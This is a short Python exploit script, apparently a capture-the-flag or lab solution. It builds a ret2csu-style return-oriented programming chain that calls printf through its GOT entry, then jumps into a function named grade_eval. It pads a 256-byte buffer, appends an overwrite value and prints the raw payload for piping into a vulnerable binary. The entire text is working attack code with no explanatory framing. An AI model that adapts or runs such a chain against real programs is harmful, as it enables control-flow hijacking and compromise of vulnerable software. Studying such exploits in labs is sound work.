#!/usr/bin/env python3
import sys

def p64(value):
    return value.to_bytes(8, byteorder="little")

rop = [
    0x40189a,       # pop rbx, rbp, r12, r13, r14, r15
    0,
    1,
    0x602028,       # printf@GOT
    0x4018c8,       # format string
    0x41,           # 'A'
    0,
    0x401880,       # CSU call

    0,              # CSU cleanup: add rsp, 8
    0, 0, 0, 0, 0, 0,  # pop 6 registers
    0x401677,       # grade_eval：跳过 printf 分支，执行 fflush(stdout)
]

payload = b"".join(p64(x) for x in rop)
payload += b"B" * (256 - len(payload))
payload += p64(200)[:4]

sys.stdout.buffer.write(payload)